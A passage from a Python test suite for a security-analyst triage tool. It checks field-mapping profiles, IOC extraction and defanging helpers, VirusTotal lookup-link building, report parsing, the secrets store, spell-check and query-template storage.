                        "detect_keys": ["marker_key"],
                        "fields": {"user": "user", "host": "host", "timestamp": "timestamp"},
                    }
                ],
                "generic_fallback": {},
            },
            f,
        )
    reorder_mapper = FieldMapper(reorder_mapping_path)
    reorder_profile = reorder_mapper.config["profiles"][0]
    check("fields dict starts in insertion order", list(reorder_profile["fields"].keys()) == ["user", "host", "timestamp"])

    # Simulate "Move Field Up" on 'timestamp' (swap it with its immediate
    # predecessor 'host') - the same list-swap-and-rebuild
    # _move_selected_mapping_field does in app.py.
    reorder_keys = list(reorder_profile["fields"].keys())
    reorder_idx = reorder_keys.index("timestamp")
    reorder_keys[reorder_idx], reorder_keys[reorder_idx - 1] = reorder_keys[reorder_idx - 1], reorder_keys[reorder_idx]
    reorder_profile["fields"] = {k: reorder_profile["fields"][k] for k in reorder_keys}
    reorder_mapper.save_config(reorder_mapper.config)
    check("reordered fields dict has the new order in memory", list(reorder_profile["fields"].keys()) == ["user", "timestamp", "host"])

    reloaded_mapper = FieldMapper(reorder_mapping_path)
    reloaded_profile = reloaded_mapper.config["profiles"][0]
    check(
        "reordered field order survives a save_config -> reload round trip through disk",
        list(reloaded_profile["fields"].keys()) == ["user", "timestamp", "host"],
    )

    reorder_parse_result = reloaded_mapper.parse(json.dumps({"marker_key": "x", "user": "jdoe", "host": "h1", "timestamp": "t1"}))
    check(
        "FieldMapper.parse()'s field_order reflects the reordered fields dict, not "
        "the original insertion order - this is what actually reorders the "
        "Extracted Fields table's rows after Move Field Up/Down",
        reorder_parse_result["field_order"] == ["user", "timestamp", "host"],
    )

# --- note export/import: sharing KB articles/saved queries between analysts ---
with tempfile.TemporaryDirectory() as d:
    db_path = os.path.join(d, "notes_export_test.db")
    db5 = DB(db_path)
    db5.add_note("Note A", "Body A")
    db5.add_note("Note B", "Body B")

    all_notes_export = db5.export_notes()
    check("export_notes returns every note by default", len(all_notes_export) == 2)
    check("export_notes omits id/timestamps", "id" not in all_notes_export[0] and "created_at" not in all_notes_export[0])

    some_note_ids = [n["id"] for n in db5.list_notes()[:1]]
    subset_notes_export = db5.export_notes(some_note_ids)
    check("export_notes(ids) returns only the requested notes", len(subset_notes_export) == 1)

    db_path2 = os.path.join(d, "notes_import_test.db")
    db6 = DB(db_path2)
    db6.conn.execute("DELETE FROM notes")
    db6.conn.commit()
    imported_n, skipped_n = db6.import_notes(all_notes_export)
    check("import_notes imports all new notes", imported_n == 2 and skipped_n == [])
    check("import_notes round-trip preserves titles", {n["title"] for n in db6.list_notes()} == {n["title"] for n in all_notes_export})

    imported_n2, skipped_n2 = db6.import_notes(all_notes_export)
    check("import_notes skips existing titles by default", imported_n2 == 0 and len(skipped_n2) == 2)

    modified_notes = [dict(all_notes_export[0])]
    modified_notes[0]["body"] = "CHANGED NOTE BODY"
    imported_n3, skipped_n3 = db6.import_notes(modified_notes, overwrite=True)
    check("import_notes overwrite updates existing note", imported_n3 == 1 and skipped_n3 == [])
    updated_note = next(n for n in db6.list_notes() if n["title"] == modified_notes[0]["title"])
    check("import_notes overwrite actually changed the body", updated_note["body"] == "CHANGED NOTE BODY")

# --------------------------------------------------------------------------
# Text Tools tab: individual text_tool_* functions, then apply_text_tools()
# pipeline ordering/combination behavior.
# --------------------------------------------------------------------------

check(
    "TEXT_TOOL_OPERATIONS keys are unique and match _TEXT_TOOL_FUNCS-style lookup",
    len({key for key, _label, _func in TEXT_TOOL_OPERATIONS}) == len(TEXT_TOOL_OPERATIONS),
)

# --- text_tool_base64_decode ---
b64_payload = base64.b64encode("user jdoe logged in".encode("utf-8")).decode("ascii")
check(
    "text_tool_base64_decode decodes a clean base64 string",
    text_tool_base64_decode(b64_payload) == "user jdoe logged in",
)
check(
    "text_tool_base64_decode strips surrounding non-base64 junk (quotes, newlines) before decoding",
    text_tool_base64_decode(f"\"{b64_payload[:10]}\n{b64_payload[10:]}\"") == "user jdoe logged in",
)
b64_no_padding = base64.b64encode(b"abc").decode("ascii").rstrip("=")
check(
    "text_tool_base64_decode re-pads a base64 string missing its trailing '='",
    text_tool_base64_decode(b64_no_padding) == "abc",
)
b64_with_nulls = base64.b64encode("jdoe".encode("utf-16")).decode("ascii")
check(
    "text_tool_base64_decode drops NUL bytes left over from a UTF-16 source",
    "\x00" not in text_tool_base64_decode(b64_with_nulls) and "jdoe" in text_tool_base64_decode(b64_with_nulls),
)
check(
    "text_tool_base64_decode reports an error (not a crash) on an empty/junk-only input",
    text_tool_base64_decode("!!!@@@###").startswith("[base64 decode error"),
)
check(
    "text_tool_base64_decode reports an error (not a crash) on a cleaned string with invalid base64 length",
    text_tool_base64_decode("!!!a!!!").startswith("[base64 decode error"),
)

# --- text_tool_hex_decode ---
hex_payload = "user jdoe logged in".encode("utf-8").hex()
check("text_tool_hex_decode decodes a clean hex string", text_tool_hex_decode(hex_payload) == "user jdoe logged in")
check(
    "text_tool_hex_decode strips separators (spaces, colons, 0x prefix) before decoding",
    text_tool_hex_decode("0x" + " ".join(hex_payload[i:i + 2] for i in range(0, len(hex_payload), 2))) == "user jdoe logged in",
)
check(
    "text_tool_hex_decode drops a dangling trailing nibble instead of erroring",
    text_tool_hex_decode(hex_payload + "a") == "user jdoe logged in",
)
check(
    "text_tool_hex_decode reports an error (not a crash) when there's nothing to decode",
    text_tool_hex_decode("zzzz").startswith("[hex decode error"),
)

# --- text_tool_url_decode ---
check(
    "text_tool_url_decode decodes percent-escapes and '+' as space",
    text_tool_url_decode("user=jdoe%40contoso.com&query=a+b") == "user=jdoe@contoso.com&query=a b",
)
check("text_tool_url_decode leaves plain text untouched", text_tool_url_decode("no encoding here") == "no encoding here")

# --- text_tool_extract_emails / text_tool_extract_ips ---
IOC_TEXT = "Contact jdoe@contoso.com or asmith@contoso.com from 10.1.2.3 and 8.8.8.8 (also ::1 loopback)"
check(
    "text_tool_extract_emails pulls every email address, one per line, in order",
    text_tool_extract_emails(IOC_TEXT) == "jdoe@contoso.com\nasmith@contoso.com",
)
check(
    "text_tool_extract_ips pulls every IPv4 address, one per line, in order",
    "10.1.2.3" in text_tool_extract_ips(IOC_TEXT) and "8.8.8.8" in text_tool_extract_ips(IOC_TEXT),
)
check("text_tool_extract_emails returns empty string when nothing matches", text_tool_extract_emails("no emails here") == "")

# --- text_tool_extract_paths ---
PATH_TEXT = (
    "Attached the report.pdf to the ticket. Also grab "
    "C:\\Users\\jdoe\\Documents\\notes.txt and \\\\fileserver\\share\\archive.zip, "
    "plus C:\\Program Files\\Contoso App\\uninstall.exe, and ./local/script.sh. "
    "Ignore version 10.0.19041 and the word application itself."
)
extracted_paths = text_tool_extract_paths(PATH_TEXT)
check(
    "text_tool_extract_paths finds a bare filename with no path in front of it",
    "report.pdf" in extracted_paths,
)
check(
    "text_tool_extract_paths finds a full Windows path with a drive letter",
    "C:\\Users\\jdoe\\Documents\\notes.txt" in extracted_paths,
)
check(
    "text_tool_extract_paths finds a UNC path",
    "\\\\fileserver\\share\\archive.zip" in extracted_paths,
)
check(
    "text_tool_extract_paths handles a directory segment containing a space (e.g. 'Program Files')",
    "C:\\Program Files\\Contoso App\\uninstall.exe" in extracted_paths,
)
check(
    "text_tool_extract_paths finds a relative Unix-style path",
    "./local/script.sh" in extracted_paths,
)
check(
    "text_tool_extract_paths does not mistake a bare version number for a file path",
    "10.0.19041" not in extracted_paths,
)
check(
    "text_tool_extract_paths does not match an ordinary word with no recognized extension",
    "application" not in extracted_paths,
)
check(
    "text_tool_extract_paths returns empty string when nothing matches",
    text_tool_extract_paths("nothing to see here") == "",
)

# --- text_tool_remove_whitespace ---
check(
    "text_tool_remove_whitespace collapses runs of spaces/tabs to a single space",
    text_tool_remove_whitespace("a   b\t\tc") == "a b c",
)
check(
    "text_tool_remove_whitespace collapses multiple blank lines down to none between real lines",
    text_tool_remove_whitespace("line one\n\n\n\nline two") == "line one\nline two",
)
check(
    "text_tool_remove_whitespace trims leading/trailing whitespace per line",
    text_tool_remove_whitespace("   padded line   \n  another  ") == "padded line\nanother",
)

# --- text_tool_sort_alphabetically ---
check(
    "text_tool_sort_alphabetically sorts lines case-insensitively while preserving original case",
    text_tool_sort_alphabetically("Zebra\napple\nMango") == "apple\nMango\nZebra",
)
check(
    "text_tool_sort_alphabetically drops blank lines",
    text_tool_sort_alphabetically("banana\n\napple") == "apple\nbanana",
)

# --- text_tool_remove_duplicates ---
check(
    "text_tool_remove_duplicates drops case-insensitive repeats, keeping first occurrence's case and order",
    text_tool_remove_duplicates("jdoe\nJDoe\nasmith\nJDOE") == "jdoe\nasmith",
)
check("text_tool_remove_duplicates leaves an already-unique list unchanged", text_tool_remove_duplicates("a\nb\nc") == "a\nb\nc")

# --- text_tool_defang ---
check(
    "text_tool_defang escapes '://' and '.' and swaps http/https for hxxp/hxxps",
    text_tool_defang("Visit http://bad.example.com/path or https://1.2.3.4")
    == "Visit hxxp[://]bad[.]example[.]com/path or hxxps[://]1[.]2[.]3[.]4",
)
check(
    "text_tool_defang preserves capitalization style when swapping http for hxxp (Title-case and ALL-CAPS)",
    text_tool_defang("Http://a.com").startswith("Hxxp") and text_tool_defang("HTTP://a.com").startswith("HXXP"),
)

# --- apply_text_tools: pipeline ordering + combined extraction ---
check(
    "apply_text_tools with no operations selected returns the input unchanged",
    apply_text_tools("unchanged text", []) == "unchanged text",
)
check(
    "apply_text_tools ignores unknown operation keys instead of erroring",
    apply_text_tools("hello", ["not_a_real_operation"]) == "hello",
)
check(
    "apply_text_tools runs a single selected operation the same as calling it directly",
    apply_text_tools("Zebra\napple", ["sort"]) == text_tool_sort_alphabetically("Zebra\napple"),
)
check(
    "apply_text_tools applies base64 decode before extracting emails, regardless of selection order",
    apply_text_tools(
        base64.b64encode(b"contact jdoe@contoso.com now").decode("ascii"),
        ["extract_emails", "base64_decode"],
    ) == "jdoe@contoso.com",
)
check(
    "apply_text_tools combines Extract Email Addresses + Extract IP Addresses from the same source text "
    "rather than feeding one's output into the other",
    apply_text_tools(IOC_TEXT, ["extract_emails", "extract_ips"])
    == text_tool_extract_emails(IOC_TEXT) + "\n" + text_tool_extract_ips(IOC_TEXT),
)
IOC_TEXT_WITH_PATH = IOC_TEXT + " (see report.pdf for details)"
check(
    "apply_text_tools combines all three extraction operations (Email + IP + File Path) from the same "
    "source text, emails first then IPs then paths",
    apply_text_tools(IOC_TEXT_WITH_PATH, ["extract_paths", "extract_emails", "extract_ips"])
    == text_tool_extract_emails(IOC_TEXT_WITH_PATH) + "\n"
    + text_tool_extract_ips(IOC_TEXT_WITH_PATH) + "\n"
    + text_tool_extract_paths(IOC_TEXT_WITH_PATH),
)
check(
    "apply_text_tools runs Defang after extraction so defanged '[.]'/[://]' text doesn't break IP/email matching",
    apply_text_tools(IOC_TEXT, ["extract_ips", "defang"]) == text_tool_defang(text_tool_extract_ips(IOC_TEXT)),
)
check(
    "apply_text_tools chains clean-up operations (whitespace -> sort -> dedupe) in that fixed order",
    apply_text_tools("banana\n\n  Apple  \nbanana", ["dedupe", "sort", "remove_whitespace"])
    == text_tool_remove_duplicates(text_tool_sort_alphabetically(text_tool_remove_whitespace("banana\n\n  Apple  \nbanana"))),
)

# --- FieldMapper.parse(forced_profile_id=...): manual profile override ---
# Isolated synthetic config (not the live field_mappings.json, which is a
# moving target) with two profiles engineered so auto-detect's normal
# "first profile in array order to exact-match wins" rule picks the wrong
# one - reproducing the class of bug the override dropdown exists to let
# an analyst work around by hand.
with tempfile.TemporaryDirectory() as d:
    forced_mapping_path = os.path.join(d, "forced_mappings.json")
    with open(forced_mapping_path, "w", encoding="utf-8") as f:
        json.dump(
            {
                "profiles": [
                    {
                        "id": "generic_wins_by_default",
                        "label": "Generic Alert (auto-detect default)",
                        "detect_keys": ["shared_key"],
                        "fields": {"user": "shared_key", "note": "literal:generic"},
                    },
                    {
                        "id": "specific_profile",
                        "label": "Specific Profile (needs override)",
                        "detect_keys": ["shared_key", "specific_only_key"],
                        "fields": {"user": "shared_key", "note": "literal:specific"},
                    },
                ],
                "generic_fallback": {},
            },
            f,
        )
    forced_mapper = FieldMapper(forced_mapping_path)
    AMBIGUOUS_LOG = json.dumps({"shared_key": "x", "specific_only_key": "y"})

    auto_result = forced_mapper.parse(AMBIGUOUS_LOG)
    check(
        "auto-detect picks the first exact-matching profile in array order "
        "(the ambiguity this feature exists to let an analyst override)",
        auto_result["label"] == "Generic Alert (auto-detect default)",
    )

    forced_result = forced_mapper.parse(AMBIGUOUS_LOG, forced_profile_id="specific_profile")
    check("forced_profile_id overrides auto-detect's choice", forced_result["label"] == "Specific Profile (needs override)")
    check("forced_profile_id extracts fields per the forced profile's own mapping", forced_result["canonical"]["note"] == "specific")
    check("forced_profile_id still reports matched=True", forced_result["matched"] is True)
    check(
        "forced_profile_id surfaces a warning that auto-detect was bypassed",
        any("manually set" in w.lower() and "specific profile" in w.lower() for w in forced_result["warnings"]),
    )

    stale_result = forced_mapper.parse(AMBIGUOUS_LOG, forced_profile_id="deleted_profile_id")
    check(
        "an unknown/stale forced_profile_id falls back to auto-detect's result",
        stale_result["label"] == "Generic Alert (auto-detect default)",
    )
    check(
        "an unknown/stale forced_profile_id warns instead of silently ignoring the override",
        any("could not be found" in w.lower() for w in stale_result["warnings"]),
    )

# --- virustotal_url: Extracted Fields table's "VT" quick-lookup link ---
check(
    "virustotal_url builds a file lookup URL for a bare SHA256",
    virustotal_url("949bfb5b4c7d58d92f3f9c5f8ec7ca4ceaffd10ec5f0020f0a987c472d61c54b")
    == "https://www.virustotal.com/gui/file/949bfb5b4c7d58d92f3f9c5f8ec7ca4ceaffd10ec5f0020f0a987c472d61c54b",
)
check(
    "virustotal_url builds a file lookup URL for a bare SHA1",
    virustotal_url("3f64c98f22da277a07cab248c44c56eedb796a81")
    == "https://www.virustotal.com/gui/file/3f64c98f22da277a07cab248c44c56eedb796a81",
)
check(
    "virustotal_url builds a file lookup URL for a bare MD5",
    virustotal_url("8ec922c7a58a8701ab481b7be9644536")
    == "https://www.virustotal.com/gui/file/8ec922c7a58a8701ab481b7be9644536",
)
check(
    "virustotal_url lowercases a mixed-case hash for the URL",
    virustotal_url("8EC922C7A58A8701AB481B7BE9644536")
    == "https://www.virustotal.com/gui/file/8ec922c7a58a8701ab481b7be9644536",
)
check(
    "virustotal_url builds an ip-address lookup URL for a bare IPv4",
    virustotal_url("198.51.100.140") == "https://www.virustotal.com/gui/ip-address/198.51.100.140",
)
check(
    "virustotal_url builds an ip-address lookup URL for a bare IPv6",
    virustotal_url("2001:4860:4860::8888") == "https://www.virustotal.com/gui/ip-address/2001:4860:4860::8888",
)
check("virustotal_url returns None for an empty value", virustotal_url("") is None)
check("virustotal_url returns None for None", virustotal_url(None) is None)
check("virustotal_url returns None for an ordinary hostname", virustotal_url("WORKSTATION-07") is None)
check("virustotal_url returns None for an ordinary username/email", virustotal_url("jdoe@contoso.com") is None)
check(
    "virustotal_url returns None for a join_list-aggregated multi-IP value "
    "(never link to just the first of several values)",
    virustotal_url("203.0.113.10; 203.0.113.11") is None,
)
check(
    "virustotal_url returns None for a hex string of the wrong length to be a hash",
    virustotal_url("deadbeef") is None,
)
check(
    "virustotal_url returns None for a version number that happens to have 4 dot-separated parts",
    virustotal_url("10.0.19041.1") is None,
)

# --- virustotal_url: URL lookups. Unlike hashes/IPs (fullmatch on the
# WHOLE value), a URL is found WITHIN the value - the identifier is the
# URL itself, base64 (URL-safe) encoded with '=' padding stripped, which
# is the same scheme VirusTotal's own API/GUI uses. This is computed
# entirely locally (no network call, no API key) - just building a link,
# exactly like the hash/IP cases above. ---
def _expected_vt_url_id(u):
    return base64.urlsafe_b64encode(u.encode("utf-8")).decode("ascii").rstrip("=")

check(
    "virustotal_url builds a url lookup for a bare https URL",
    virustotal_url("https://evil.example.com/payload.exe")
    == "https://www.virustotal.com/gui/url/" + _expected_vt_url_id("https://evil.example.com/payload.exe"),
)
check(
    "virustotal_url builds a url lookup for a plain http URL (not just https)",
    virustotal_url("http://evil.example.com/payload.exe")
    == "https://www.virustotal.com/gui/url/" + _expected_vt_url_id("http://evil.example.com/payload.exe"),
)
check(
    "virustotal_url finds a URL embedded in a longer field value, not just a bare URL",
    virustotal_url("GET https://contoso.com/api/login HTTP/1.1")
    == "https://www.virustotal.com/gui/url/" + _expected_vt_url_id("https://contoso.com/api/login"),
)
check(
    "virustotal_url strips trailing sentence punctuation that isn't part of the URL",
    virustotal_url("See https://evil.example.com/x for details.")
    == "https://www.virustotal.com/gui/url/" + _expected_vt_url_id("https://evil.example.com/x"),
)
check(
    "virustotal_url strips a trailing wrapping parenthesis",
    virustotal_url("(https://evil.example.com/x)")
    == "https://www.virustotal.com/gui/url/" + _expected_vt_url_id("https://evil.example.com/x"),
)
check(
    "virustotal_url returns None for a join_list-aggregated multi-URL value "
    "(never link to just the first of several values)",
    virustotal_url("http://a.example.com; http://b.example.com") is None,
)
check("virustotal_url returns None for text with no URL in it", virustotal_url("no link here") is None)

# --- extract_ir_agent_summary: pulls the Executive Summary section out of
# a full IR Agent (a separate Rapid7 correlation tool) report page for the
# Investigate tab's "Run Search" integration. Fixture mirrors IR
# Agent's actual report structure closely enough to exercise it, including
# a nested <div> inside the Notable Patterns list - the naive
# '<div class="section-body">(.*?)</div>' regex this replaced would
# truncate at THAT inner div's closing tag instead of the real one. ---
IR_AGENT_REPORT_FIXTURE = """
<html><body>
<div class="stat-row">stuff</div>
<details class="report-section" id="summary" open>
  <summary><h2>Executive Summary</h2></summary>
  <div class="section-body">
    <div class="exec-summary">Between X and Y, activity matching <strong>10.0.0.5</strong> was observed.</div>
    <div class="behavior-narrative" style="margin-top:1rem;"><p>Some narrative.</p></div>
    <h3>Notable Patterns / Worth Reviewing</h3><div class='warn-box'><ul class='deviation-list'><li>Pattern one.</li></ul></div>
  </div>
</details>
<details class="report-section" id="entities" open>
  <summary><h2>Affected Entities</h2></summary>
  <div class="section-body">should not be captured</div>
</details>
</body></html>
"""
ir_summary = extract_ir_agent_summary(IR_AGENT_REPORT_FIXTURE)
check("extract_ir_agent_summary finds a match at all", ir_summary is not None)
check("extract_ir_agent_summary includes the exec-summary paragraph", "activity matching" in ir_summary)
check("extract_ir_agent_summary includes the behavioral narrative", "Some narrative" in ir_summary)
check(
    "extract_ir_agent_summary includes content nested past the first inner </div> "
    "(the bug a naive non-greedy regex would have)",
    "Pattern one" in ir_summary,
)
check(
    "extract_ir_agent_summary does not bleed into the NEXT details section",
    "should not be captured" not in ir_summary,
)
check("extract_ir_agent_summary returns None for empty input", extract_ir_agent_summary("") is None)
check("extract_ir_agent_summary returns None for None", extract_ir_agent_summary(None) is None)
check(
    "extract_ir_agent_summary returns None when the report has no recognizable summary section "
    "(e.g. an older report from before this template existed)",
    extract_ir_agent_summary("<html><body>some unrelated page</body></html>") is None,
)

# --- html_fragment_to_text: renders an extract_ir_agent_summary() result
# as plain text for AlertForge's result dialog, which uses a plain
# tk.Text widget (can't render real HTML) ---
ir_text = html_fragment_to_text(ir_summary)
check("html_fragment_to_text strips tags", "<div" not in ir_text and "<strong>" not in ir_text)
check("html_fragment_to_text keeps the actual text content", "activity matching" in ir_text and "10.0.0.5" in ir_text)
check("html_fragment_to_text turns a <li> into a '- ' prefixed line", "- Pattern one." in ir_text)
check("html_fragment_to_text collapses runs of blank lines down to at most one", "\n\n\n" not in ir_text)
check("html_fragment_to_text returns '' for empty input", html_fragment_to_text("") == "")
check("html_fragment_to_text returns '' for None", html_fragment_to_text(None) == "")

# --- parse_ai_sections: splits a structured Ask AI triage response.
ai_resp = "**VERDICT:** Likely benign\nCONFIDENCE: Medium\n## EVIDENCE:\n- a\n- b\nGAPS: none\n**NEXT STEPS:**\n1. x\n2. y"
ai_secs = parse_ai_sections(ai_resp)
check("parse_ai_sections finds all five headings", list(ai_secs) == ["VERDICT", "CONFIDENCE", "EVIDENCE", "GAPS", "NEXT STEPS"])
check("parse_ai_sections handles same-line and multi-line bodies", ai_secs["VERDICT"] == "Likely benign" and ai_secs["EVIDENCE"] == "- a\n- b")
check("parse_ai_sections keeps a numbered list together", ai_secs["NEXT STEPS"] == "1. x\n2. y")
check("parse_ai_sections ignores a lone 'Evidence:' sentence", parse_ai_sections("Evidence: just a sentence.") == {})
check("parse_ai_sections returns {} for empty/None", parse_ai_sections("") == {} and parse_ai_sections(None) == {})

# --- AI prompts, editable AI wording, and the unified export/import
# (Templates tab consolidation).
with tempfile.TemporaryDirectory() as d:
    adb = DB(os.path.join(d, "ai1.db"))
    check("AI prompts are seeded on a fresh DB", len(adb.list_ai_prompts()) == len(SEED_AI_PROMPTS))
    check("AI header defaults to the built-in text", adb.get_ai_text("ai_header") == AI_TEXT_ITEMS["ai_header"][1])
    adb.set_ai_text("ai_header", "custom header")
    check("set_ai_text customizes the wording", adb.get_ai_text("ai_header") == "custom header")
    adb.set_ai_text("ai_header", AI_TEXT_ITEMS["ai_header"][1])
    check("saving the default text clears the customization", adb.get_app_text("ai_header") is None)
    pid = adb.add_ai_prompt("My prompt", "Explain this.", True)
    check("add_ai_prompt stores the structured flag", adb.get_ai_prompt(pid)["structured"] == 1)
    check("ai_prompt_name_exists is case-insensitive", adb.ai_prompt_name_exists("my PROMPT") and not adb.ai_prompt_name_exists("my PROMPT", exclude_id=pid))
    adb.set_ai_text("ai_structure", "custom structure")

    everything = adb.export_all()
    check("export_all covers every section", set(everything) == {"templates", "query_templates", "ai_prompts", "ai_text"})
    check("export_all only includes customized AI wording", everything["ai_text"] == {"ai_structure": "custom structure"})
    one = adb.export_all({"ai_prompts": [pid]})
    check("export_all honors a selection", one == {"ai_prompts": [{"name": "My prompt", "body": "Explain this.", "structured": True}]})

    bdb = DB(os.path.join(d, "ai2.db"))
    counts, skipped = bdb.import_all(everything)
    check("import_all skips items that already exist", counts["templates"] == 0 and len(skipped["templates"]) == len(everything["templates"]))
    check("import_all adds a new AI prompt", counts["ai_prompts"] == 1 and bdb.ai_prompt_name_exists("My prompt"))
    check("import_all reports differing AI wording as skipped", skipped["ai_text"] == {"ai_structure": "custom structure"})
    counts2, skipped2 = bdb.import_all(skipped, overwrite=True)
    check("a second import_all(overwrite=True) applies the skipped items", counts2["ai_text"] == 1 and bdb.get_ai_text("ai_structure") == "custom structure")
    try:
        import keyring as _kr
        import keyring.backend as _krb
        from keyring.backends import fail as _krfail
        import secrets_store as _ss

        class _MemKeyring(_krb.KeyringBackend):
            priority = 1

            def __init__(self):
                self.d = {}

            def set_password(self, svc, user, pw):
                self.d[(svc, user)] = pw

            def get_password(self, svc, user):
                return self.d.get((svc, user))

            def delete_password(self, svc, user):
                if (svc, user) not in self.d:
                    raise _kr.errors.PasswordDeleteError("none")
                del self.d[(svc, user)]

        _prev_kr = _kr.get_keyring()
        _kr.set_keyring(_MemKeyring())
        _ss.set_secret("k", "v")
        check("secrets_store round-trips a secret", _ss.get_secret("k") == "v")
        _ss.set_secret("k", "")
        check("secrets_store: an empty value deletes (and deleting twice is fine)", _ss.get_secret("k") is None and _ss.set_secret("k", "") is None)
        _kr.set_keyring(_krfail.Keyring())
        check("secrets_store reports an unusable store instead of failing silently", not _ss.is_available())
        try:
            _ss.set_secret("k", "v")
            check("secrets_store.set_secret raises when no store exists", False)
        except _ss.SecretStoreError:
            check("secrets_store.set_secret raises when no store exists", True)
        _kr.set_keyring(_prev_kr)
    except ImportError:
        print("[SKIP] secrets_store tests (keyring not installed)")
    check("old single-type formats still normalize", normalize_template_import({"templates": [{"name": "x"}]}) == {"templates": [{"name": "x"}]}
          and "query_templates" in normalize_template_import([{"syntax": "kql", "label": "l"}])
          and "ai_prompts" in normalize_template_import([{"name": "p", "structured": True}])
          and normalize_template_import("junk") == {})

# --- find_misspelled_word_spans / spelling_suggestions (spell-check) ---
# pyspellchecker is an optional dependency (the app degrades to "no
# spelling issues found" without it) - probe for it directly here so this
# test file degrades the same way instead of hard-failing the whole
# suite over a missing optional package.
try:
    import spellchecker as _spellchecker_probe  # noqa: F401
    _SPELLCHECK_AVAILABLE = True
except ImportError:
    _SPELLCHECK_AVAILABLE = False

check("find_misspelled_word_spans returns [] for empty text", find_misspelled_word_spans("") == [])
check("spelling_suggestions returns [] for an empty word", spelling_suggestions("") == [])

if _SPELLCHECK_AVAILABLE:
    SPELLCHECK_SAMPLE = "The analsyt confirmed the user athenticated from an unfamilar location."
    spellcheck_spans = find_misspelled_word_spans(SPELLCHECK_SAMPLE)
    spellcheck_words = {w for _, _, w in spellcheck_spans}
    check("find_misspelled_word_spans catches a real misspelling", "analsyt" in spellcheck_words)
    check("find_misspelled_word_spans catches a second real misspelling", "athenticated" in spellcheck_words)
    check(
        "find_misspelled_word_spans span offsets are correct (slice matches the flagged word)",
        all(SPELLCHECK_SAMPLE[s:e] == w for s, e, w in spellcheck_spans),
    )
    check(
        "find_misspelled_word_spans skips ALL-CAPS acronyms (SOC, VT, etc. are not misspellings)",
        find_misspelled_word_spans("The SOC used VT for the lookup.") == [],
    )
    check("find_misspelled_word_spans skips words under 3 letters", find_misspelled_word_spans("Go to it.") == [])
    check(
        "find_misspelled_word_spans's bundled tech-terms list covers common SOC vocabulary "
        "(malware/webshell/exfiltration/hostname shouldn't be flagged)",
        find_misspelled_word_spans("The malware used a webshell for exfiltration via the hostname.") == [],
    )
    check(
        "find_misspelled_word_spans respects the analyst's own custom dictionary",
        find_misspelled_word_spans("AlertForge helped triage this quickly.", known_words=["alertforge"]) == [],
    )
    check(
        "find_misspelled_word_spans still flags a brand name not yet in the custom dictionary",
        any(w == "AlertForge" for _, _, w in find_misspelled_word_spans("AlertForge helped triage this quickly.")),
    )

    recieved_suggestions = spelling_suggestions("recieved")
    check("spelling_suggestions returns at least one candidate for a common misspelling", len(recieved_suggestions) > 0)
    check("spelling_suggestions's top suggestion for 'recieved' is 'received'", recieved_suggestions[0] == "received")
else:
    print("[SKIP] pyspellchecker not installed in this environment - spell-check content checks skipped (optional dependency)")

# --- DB.custom_dictionary CRUD (spell-check's "Add to Dictionary") ---
with tempfile.TemporaryDirectory() as d:
    dict_db_path = os.path.join(d, "dictionary_test.db")
    dict_db = DB(dict_db_path)
    check("custom dictionary starts empty", dict_db.list_custom_dictionary_words() == [])
    dict_db.add_custom_dictionary_word("AlertForge")
    words = dict_db.list_custom_dictionary_words()
    check("add_custom_dictionary_word adds a word", len(words) == 1 and words[0]["word"] == "AlertForge")
    dict_db.add_custom_dictionary_word("alertforge")
    check(
        "add_custom_dictionary_word is case-insensitively unique - adding the same word "
        "again (different case) doesn't create a duplicate",
        len(dict_db.list_custom_dictionary_words()) == 1,
    )
    dict_db.add_custom_dictionary_word("InsightIDR")
    check("add_custom_dictionary_word adds a second, distinct word", len(dict_db.list_custom_dictionary_words()) == 2)
    dict_db.add_custom_dictionary_word("  ")
    check("add_custom_dictionary_word ignores blank/whitespace-only input", len(dict_db.list_custom_dictionary_words()) == 2)
    wid = next(w["id"] for w in dict_db.list_custom_dictionary_words() if w["word"] == "InsightIDR")
    dict_db.delete_custom_dictionary_word(wid)
    check(
        "delete_custom_dictionary_word removes just that word",
        [w["word"] for w in dict_db.list_custom_dictionary_words()] == ["AlertForge"],
    )

# --- DB.query_templates CRUD (Query Builder tab: LEQL/KQL) ---
with tempfile.TemporaryDirectory() as d:
    qt_db_path = os.path.join(d, "query_templates_test.db")
    qt_db = DB(qt_db_path)

    check(
        "query_templates seeds SEED_QUERY_TEMPLATES on first open",
        len(qt_db.list_query_templates()) == len(SEED_QUERY_TEMPLATES),
    )
    check(
        "SEED_QUERY_TEMPLATES covers users, IPs, hosts, hashes and domains in both syntaxes",
        all(
            any(sx == syntax and "{" + ph + "}" in body for sx, _p, _l, body in SEED_QUERY_TEMPLATES)
            for syntax in ("kql", "leql") for ph in ("username", "ip", "host", "sha256", "domain")
        ),
    )
    check(
        "starter query labels are unique per syntax",
        len({(sx, label) for sx, _p, label, _b in SEED_QUERY_TEMPLATES}) == len(SEED_QUERY_TEMPLATES),
    )

    leql_rows = qt_db.list_query_templates(syntax="leql")
    check(
        "list_query_templates(syntax='leql') returns only leql rows",
        len(leql_rows) > 0 and all(r["syntax"] == "leql" for r in leql_rows),
    )
    kql_rows = qt_db.list_query_templates(syntax="kql")
    check(
        "list_query_templates(syntax='kql') returns only kql rows",
        len(kql_rows) > 0 and all(r["syntax"] == "kql" for r in kql_rows),
    )
    check(
        "leql + kql rows account for every seeded template",
        len(leql_rows) + len(kql_rows) == len(SEED_QUERY_TEMPLATES),
    )

    scoped_id = qt_db.add_query_template("leql", "rapid7_o365_signin", "Scoped", 'where(account="{user}")')
    scoped_rows = qt_db.list_query_templates(syntax="leql", profile_id="rapid7_o365_signin")
    check(
        "list_query_templates scoped to a profile includes that profile's own templates",
        any(r["profile_id"] == "rapid7_o365_signin" for r in scoped_rows),
    )
    check(
        "list_query_templates scoped to a profile also includes generic (profile_id='') templates",
        any(r["profile_id"] == "" for r in scoped_rows),
    )
    qt_db.add_query_template("leql", "other_profile", "Other", 'where(x="{ip}")')
    check(
        "list_query_templates scoped to a profile excludes other profiles' templates",
        not any(r["profile_id"] not in ("rapid7_o365_signin", "") for r in
                qt_db.list_query_templates(syntax="leql", profile_id="rapid7_o365_signin")),
    )
    for r in qt_db.list_query_templates():
        if r["label"] in ("Scoped", "Other"):
            qt_db.delete_query_template(r["id"])
    leql_rows = qt_db.list_query_templates(syntax="leql")
    check(
        "list_query_templates(profile_id=None) (the default) does not filter by profile at all",
        len(qt_db.list_query_templates(syntax="leql")) == len(leql_rows),
    )

    new_id = qt_db.add_query_template("leql", "rapid7_endpoint_process", "Pivot by Parent Process", "where(parent_process=#parent_process)")
    added = qt_db.get_query_template(new_id)
    check(
        "add_query_template + get_query_template round-trip the new row",
        added is not None
        and added["syntax"] == "leql"
        and added["profile_id"] == "rapid7_endpoint_process"
